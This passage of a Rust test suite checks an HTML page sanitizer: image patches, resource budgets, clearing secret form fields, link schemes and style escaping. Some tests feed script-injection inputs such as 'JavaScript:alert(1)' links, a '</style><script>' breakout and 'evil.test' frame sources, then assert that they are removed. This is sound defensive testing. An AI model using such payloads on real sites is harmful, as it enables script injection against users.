        assert_eq!((holder.mime, holder.bytes.as_slice()), ("image/svg+xml", &b"<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"880\" height=\"440\"></svg>"[..]), "the holder has the original's intrinsic size");
        assert_eq!(sniff(&holder.bytes), Some("image/svg+xml"));
        assert!(svg_safe(&holder.bytes));
        assert!(d.contains("<img id=\"s\" width=\"20\" src=\"r"), "a still GIF stays: {d}");
        for id in ["h", "n", "t", "m", "z"] {
            assert!(d.contains(&format!("<img id=\"{id}\" src=\"r")) && !d.contains(&format!("<img id=\"{id}\" style")), "partly captured, unmarked, not plain or without an intrinsic size: #{id} stays animated: {d}");
        }
        // 조각으로 바뀐 그림의 원본(a.gif)은 담지 않는다: 남은 GIF는 s·h·t·m뿐이다
        let gifs: Vec<&Resource> = r.resources.iter().filter(|x| x.mime == "image/gif").collect();
        assert!(gifs.len() == 4 && gifs.iter().all(|g| g.bytes != gif(2)), "{d}");
        assert_eq!(r.resources.iter().filter(|x| x.mime == "image/webp").count(), 1);
        // 조각을 줄 쪽이 없으면 예전과 같다
        let plain = sanitize(&src, &Limits::default()).expect("sanitize");
        assert_eq!(plain.stats.patched, 0);
        assert!(plain.document.contains("<img id=\"a\" class=\"demo\" style=\"max-width:100%;height:auto;padding:2px\" width=\"880\" alt=\"demo\" src=\"r"), "{}", plain.document);
    }

    /// 조각을 내주는 쪽: 조각 `left`개까지, 그림 바이트는 `bytes`. 물어 본 상자의 크기를 차례대로 `asked`에 적는다.
    struct CappedPatcher {
        left: usize,
        bytes: usize,
        asked: Vec<(f64, f64)>,
    }

    impl Patcher for CappedPatcher {
        fn patch(&mut self, b: &PatchBox) -> Option<patch::Patch> {
            self.asked.push((b.w, b.h));
            if self.left == 0 {
                return None;
            }
            self.left -= 1;
            let mut webp = b"RIFF\0\0\0\0WEBPVP8L".to_vec();
            webp.resize(self.bytes.max(webp.len()), 0);
            Some(patch::Patch { webp, plan: patch::Plan { from: patch::From::View, x: b.vx, y: b.vy, w: b.w, h: b.h, ox: 0.0, oy: 0.0, coverage: 1.0 } })
        }
    }

    /// 문서 앞쪽의 움직이는 그림들(스티커 목록)이 조각 한도를 다 써도 뒤의 프레임(지도)은 조각을 얻는다: 프레임·비디오·캔버스의 조각을 먼저 만든다.
    /// 자원 한도도 프레임 조각의 몫을 먼저 잡아 두어, 장면 조각이 그 몫을 쓰지 못하고 남은 그림은 원본으로 담긴다.
    #[test]
    fn animated_images_never_crowd_frames_out_of_patches() {
        let parts: Vec<Part> = (0..4).map(|i| part(&format!("http://site.test/dir/s{i}.gif"), "image/gif", &gif(2))).collect();
        let stickers: String = (0..4).map(|i| format!("<img id=s{i} src=s{i}.gif data-tr-pt=\"{}|0|20|20|0|1|0\" data-tr-nat=\"20|20\">", i * 20)).collect();
        let html = format!("{stickers}<iframe id=map data-tr-box=\"block|600|400\" data-tr-pt=\"0|40|600|400|0|1|0\"></iframe>");
        let src = Source::new(&html, Url::parse("http://site.test/dir/page.html").unwrap(), &parts);
        // 조각 수 한도 3: 지도 하나와 그림 둘
        let mut p = CappedPatcher { left: 3, bytes: 32, asked: Vec::new() };
        let r = sanitize_with(&src, &Limits::default(), Some(&mut p)).expect("sanitize");
        let d = &r.document;
        assert_eq!(p.asked.first(), Some(&(600.0, 400.0)), "the frame is cut first: {:?}", p.asked);
        assert!(d.contains("<tr-box id=\"map\"") && d.contains("background:url("), "the map keeps its patch: {d}");
        assert_eq!(r.stats.patched, 3, "{d}");
        assert!(d.contains("<img id=\"s2\" src=\"r") && !d.contains("<img id=\"s2\" style"), "a sticker past the cap keeps its original: {d}");
        // 자원 한도: 지도 조각(3000)을 먼저 잡아 두므로 그림 조각(각 3000)은 하나도 들어가지 않고 원본(작은 GIF)으로 담긴다. 복사본은 버려지지 않는다
        let mut p = CappedPatcher { left: 64, bytes: 3000, asked: Vec::new() };
        let r = sanitize_with(&src, &Limits { max_resource_bytes: 5000, ..Limits::default() }, Some(&mut p)).expect("a refused still frame must not reject the copy");
        let d = &r.document;
        assert!(d.contains("<tr-box id=\"map\"") && d.contains("background:url("), "the map keeps its patch: {d}");
        assert_eq!(r.stats.patched, 1, "{d}");
        assert!((0..4).all(|i| d.contains(&format!("<img id=\"s{i}\" src=\"r"))), "stickers fall back to their originals: {d}");
    }

    /// 장면 조각이 자원 한도에 걸리면 복사본 전체를 버리지 않고 원본 그림의 길로 간다(그 길의 한도 규칙만 걸린다: 원본이 한도를 넘으면 예전처럼 버린다).
    #[test]
    fn a_still_frame_over_the_budget_falls_back_to_the_original() {
        let parts = [part("http://site.test/dir/a.gif", "image/gif", &gif(2))];
        let html = "<img id=a src=a.gif data-tr-pt=\"0|0|200|100|0|1|0\" data-tr-nat=\"200|100\">";
        let src = Source::new(html, Url::parse("http://site.test/dir/page.html").unwrap(), &parts);
        let mut p = CappedPatcher { left: 1, bytes: 4000, asked: Vec::new() };
        let r = sanitize_with(&src, &Limits { max_resource_bytes: 1000, ..Limits::default() }, Some(&mut p)).expect("a refused still frame must not reject the copy");
        assert_eq!(r.stats.patched, 0);
        assert!(r.document.contains("<img id=\"a\" src=\"r0\">") && r.resources.iter().any(|x| x.id == "r0" && x.bytes == gif(2)), "{}", r.document);
        // 원본도 한도를 넘으면 예전처럼 한도 판정이다
        let mut p = CappedPatcher { left: 1, bytes: 4000, asked: Vec::new() };
        let tiny = Limits { max_resource_bytes: gif(2).len() - 1, ..Limits::default() };
        assert_eq!(sanitize_with(&src, &tiny, Some(&mut p)).unwrap_err(), Failure::ResourceBudget);
    }

    /// 프레임·비디오·읽지 못한 캔버스·읽었지만 통째로 투명한 캔버스(WebGL)는 기준 화면에서 오린 조각을 배경으로 단 상자가 된다. 읽은 캔버스는 그 그림을 그대로 쓰고,
    /// 자리 표지가 없거나 조각을 못 만들면 예전처럼 빈 상자다. 조각은 그림 자원 하나뿐이고(주소·스크립트·프레임 없음) 일부만 담긴 것은 그 자리에 놓인다.
    #[test]
    fn frames_videos_and_unreadable_canvases_become_raster_patches() {
        let blank = {
            let mut out = Vec::new();
            image::DynamicImage::ImageRgba8(image::RgbaImage::new(4, 4)).write_to(&mut std::io::Cursor::new(&mut out), image::ImageFormat::Png).unwrap();
            base64::Engine::encode(&base64::engine::general_purpose::STANDARD, out)
        };
        let drawn = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, PNG);
        let html = format!(
            "<iframe class=ad src=http://evil.test/ data-tr-box=\"inline|320|90\" data-tr-pt=\"10|20|320|90|0|1\" style=\"border:2px solid red\"></iframe>\
<video src=http://evil.test/v.mp4 poster=p.png controls data-tr-box=\"block|640|360\" data-tr-pt=\"0|-180|640|360|0|1\"></video>\
<canvas width=4 height=4 data-tr-box=\"block|4|4\" data-tr-pt=\"0|0|4|4|0|1\"></canvas>\
<canvas width=4 height=4 data-tr-box=\"block|40|40\" data-tr-pt=\"0|0|40|40|0|1\" data-tr-cv=\"data:image/png;base64,{blank}\"></canvas>\
<canvas width=4 height=4 class=read data-tr-box=\"block|4|4\" data-tr-pt=\"0|0|4|4|0|1\" data-tr-cv=\"data:image/png;base64,{drawn}\"></canvas>\
<iframe data-tr-box=\"block|50|50\"></iframe><embed data-tr-box=\"block|60|60\" data-tr-pt=\"0|0|60|60|1|0\">"
        );
        let (r, asked) = run_patched(&html);
        let d = &r.document;
        assert_eq!((r.stats.patched, r.stats.patched_partly, asked), (4, 1, 4), "{d}");
        assert!(
            d.contains("<tr-box class=\"ad\" data-tr-if style=\"border:2px solid red;display:inline-block;box-sizing:border-box;width:320px;height:90px;background:url(r0) 0px 0px/320px 90px no-repeat border-box!important;border-color:transparent!important\"></tr-box>"),
            "an inline frame keeps its size as an inline-block box with the crop over its border: {d}"
        );
        assert!(d.contains("background:url(r1) 0px 180px/640px 180px no-repeat"), "the captured half sits where it was: {d}");
        assert!(d.contains("<img class=\"read\" width=\"4\" height=\"4\" src=\""), "a canvas that read fine keeps its own pixels: {d}");
        assert!(d.contains("<tr-box data-tr-if style=\"display:block;box-sizing:border-box;width:50px;height:50px;\"></tr-box>") && d.contains("width:60px;height:60px;\"></tr-box>"), "no mark or no patch: a plain box: {d}");
        assert!(!d.contains("evil.test") && !d.contains("<video") && !d.contains("<iframe") && !d.contains("<embed") && audit(d).is_empty(), "{d}");
        assert_eq!(r.resources.iter().filter(|x| x.mime == "image/webp").count(), 4);
        // 조각을 줄 쪽이 없으면 예전과 같다
        let plain = run(&html);
        assert_eq!(plain.stats.patched, 0);
        assert!(plain.document.contains("<video") && plain.document.matches("<tr-box").count() == 4, "{}", plain.document);
    }

    /// 비밀 칸의 판정은 하나다: 이름·id가 아니라 `aria-label`·`aria-labelledby` 글·안내 글로만 비밀임이 드러나는 칸도 동결 때 복사해 온 값이 남지 않는다.
    #[test]
    fn an_input_named_only_by_its_aria_label_loses_its_value_like_any_other_secret_field() {
        let o = run("<input role=combobox id=f-83hd aria-label=\"Card number\" value=SECRET-A>\
<input id=g-1 aria-labelledby=\"l1 l2\" value=SECRET-B><span id=l1>Billing</span><span id=l2><b>Security</b> code</span>\
<input id=g-2 placeholder=\"Verification PIN\" value=SECRET-C><input aria-label=Search value=hello><input id=g-3 aria-labelledby=l3 value=world><span id=l3>City</span>\
<select aria-label=\"Card expiry\"><option value=SECRET-D selected>12</option></select><button aria-label=\"Card\" value=go>b</button>").document;
        assert!(!o.contains("SECRET"), "{o}");
        assert!(o.contains("value=\"hello\"") && o.contains("value=\"world\"") && o.contains("value=\"go\""), "ordinary fields keep theirs: {o}");
    }

    /// 비밀 위젯의 팝업은 문서 다른 곳에 붙고 `aria-controls`·`aria-owns`·`aria-activedescendant`로만 이어진다: 그 안의 고른 상태도 남기지 않는다.
    #[test]
    fn a_secret_widgets_popup_linked_only_by_aria_references_loses_its_selection_state() {
        let o = run("<input role=combobox aria-label=\"Card number\" aria-controls=pop1 aria-expanded=true>\
<input role=combobox name=card aria-owns=pop2>\
<div role=combobox aria-label=\"Security code\" aria-activedescendant=opt3 tabindex=0>x</div>\
<div id=pop1 role=listbox><div role=option aria-selected=true aria-checked=true>Visa</div></div>\
<section><div id=pop2><ul><li role=option aria-selected=true>Mastercard</li></ul></div></section>\
<div role=listbox><div id=opt3 role=option aria-selected=true>Amex</div></div>\
<input role=combobox aria-label=Language aria-controls=pop4><div id=pop4 role=listbox><div role=option aria-selected=true>한국어</div></div>").document;
        assert_eq!(o.matches("aria-selected").count(), 1, "only the Language popup keeps its selection: {o}");
        assert!(!o.contains("aria-checked") && o.contains("Visa") && o.contains("Mastercard") && o.contains("Amex"), "option text stays visible: {o}");
    }

    #[test]
    fn scroll_marks_are_validated_and_collected_in_document_order() {
        let r = run("<div data-tr-sc=\"0,140\"><div data-tr-sc=\"5.4,-2\"></div><div data-tr-sc=\"javascript:1\"></div></div>");
        assert_eq!(r.scrolls, vec![(0, 140), (5, -2)]);
        assert!(!r.document.contains("javascript") && r.document.contains("data-tr-sc=\"5,-2\""), "{}", r.document);
    }

    /// 동결 때 적은 컨트롤의 순번 표지(`data-tr-c`)는 숫자일 때만 남고, 다른 동결 표지는 남지 않는다.
    #[test]
    fn control_marks_keep_only_their_number() {
        let r = run("<button data-tr-c=\"12\">a</button><div data-tr-c=\"x\" onclick=\"go()\">b</div><i data-tr-c=\"123456\"></i><p data-tr-src=\"http://x/\">c</p>");
        assert!(r.document.contains("<button data-tr-c=\"12\">a</button>"), "{}", r.document);
        assert_eq!(r.document.matches("data-tr-").count() - r.document.matches("data-tr-settle").count(), 1, "{}", r.document);
    }

    #[test]
    fn text_survives_escaping_and_pre_keeps_its_leading_newline() {
        let r = run("<pre>\n\nline &amp; <b>2</b></pre><p>a&nbsp;b &lt;c&gt;</p>");
        assert!(r.document.contains("<pre>\n\nline &amp; <b>2</b></pre>"), "{}", r.document);
        assert!(r.document.contains("a&nbsp;b &lt;c&gt;"), "{}", r.document);
        let again = dom::parse(&r.document);
        let pre = again.nodes.iter().position(|n| matches!(&n.kind, Kind::Element(e) if e.name == "pre")).unwrap();
        assert!(again.text_of(pre).starts_with("\nline"), "the leading newline survives a reparse: {:?}", again.text_of(pre));
    }

    #[test]
    fn links_keep_only_safe_schemes_and_open_nothing_new() {
        let r = run("<a href=\"/p?x=1\" target=_blank>a</a><a href=\"mailto:a@b.c\">m</a><a href=\"#top\">t</a><a href=\"data:text/html,x\">d</a><a href=\" JavaScript:alert(1)\">j</a><a href=\"vbscript:x\">v</a>");
        assert!(r.document.contains("href=\"http://site.test/p?x=1\"") && r.document.contains("href=\"mailto:a@b.c\"") && r.document.contains("href=\"#top\""), "{}", r.document);
        assert!(!r.document.to_ascii_lowercase().contains("javascript") && !r.document.contains("data:") && !r.document.contains("vbscript") && !r.document.contains("target"), "{}", r.document);
        assert_eq!(r.document.matches("rel=\"noopener noreferrer\"").count(), 6);
    }

    #[test]
    fn limits_fail_closed() {
        fn src(html: &str) -> Source<'_> {
            Source::new(html, Url::parse("http://site.test/").unwrap(), &[])
        }
        let tiny = Limits { max_nodes: 20, ..Limits::default() };
        assert_eq!(sanitize(&src(&"<p>x</p>".repeat(30)), &tiny).unwrap_err(), Failure::TooManyNodes);
        let deep = "<div>".repeat(600);
        assert_eq!(sanitize(&src(&deep), &Limits::default()).unwrap_err(), Failure::TooDeep);
        let small = Limits { max_html_bytes: 10, ..Limits::default() };
        assert_eq!(sanitize(&src("<p>0123456789</p>"), &small).unwrap_err(), Failure::TooLarge);
        let parts = vec![Part { location: "http://site.test/a.png".into(), ctype: "image/png".into(), body: [PNG, &[0u8; 5000]].concat() }];
        let budget = Limits { max_resource_bytes: 1000, ..Limits::default() };
        let s = Source::new("<img src=a.png>", Url::parse("http://site.test/").unwrap(), &parts);
        assert_eq!(sanitize(&s, &budget).unwrap_err(), Failure::ResourceBudget);
    }

    #[test]
    fn the_title_keeps_the_page_title_without_a_mark_and_head_is_rebuilt() {
        let html = "<!doctype html><html lang=ko class=x><head><title> 안녕 </title><meta http-equiv=refresh content=0><meta name=viewport content=x><meta name=color-scheme content=\"dark light\"><link rel=icon href=/f.ico></head><body class=b>t</body></html>";
        let doc = run(html).document;
        assert!(doc.starts_with("<!doctype html><html lang=\"ko\" class=\"x\" data-tr-settle=\"\"><head><meta charset=\"utf-8\"><meta name=\"referrer\" content=\"no-referrer\"><link rel=\"stylesheet\" href=\"c0\"><title>안녕</title><meta name=\"color-scheme\" content=\"dark light\"></head><body class=\"b\">t</body></html>"), "{doc}");
        assert!(!doc.contains('⏸'));
    }

    #[test]
    fn unknown_elements_are_unwrapped_but_dangerous_ones_lose_their_content() {
        let r = run("<blink>kept</blink><marquee>also kept</marquee><noembed>gone</noembed><xmp>gone2</xmp><iframe>gone3</iframe>");
        assert!(r.document.contains("kept") && r.document.contains("also kept"), "{}", r.document);
        assert!(!r.document.contains("gone"), "{}", r.document);
    }

    #[test]
    fn the_three_style_surfaces_never_carry_a_closing_style_tag() {
        let r = run("<style>a::after{content:\"</style><script>alert(1)</script>\"}</style><p style=\"x:'</style>'\">t</p>");
        for f in r.resources.iter().filter(|f| f.mime == "text/css") {
            assert!(!String::from_utf8_lossy(&f.bytes).contains('<'));
        }
        assert!(!r.document.contains("<script") && !r.document.contains("</style"), "{}", r.document);
    }

    #[test]
    fn performance_is_bounded_for_a_large_document() {
        let html = format!("<!doctype html><html><body>{}</body></html>", "<div class=a><p>text <a href=\"/x\">link</a> <img src=a.png></p></div>".repeat(5500));
        let t = std::time::Instant::now();
        let r = run_with(&html, &[]);
        assert!(r.stats.nodes > 30_000, "{}", r.stats.nodes);
        assert!(t.elapsed().as_secs() < 10, "{:?}", t.elapsed());
    }
}
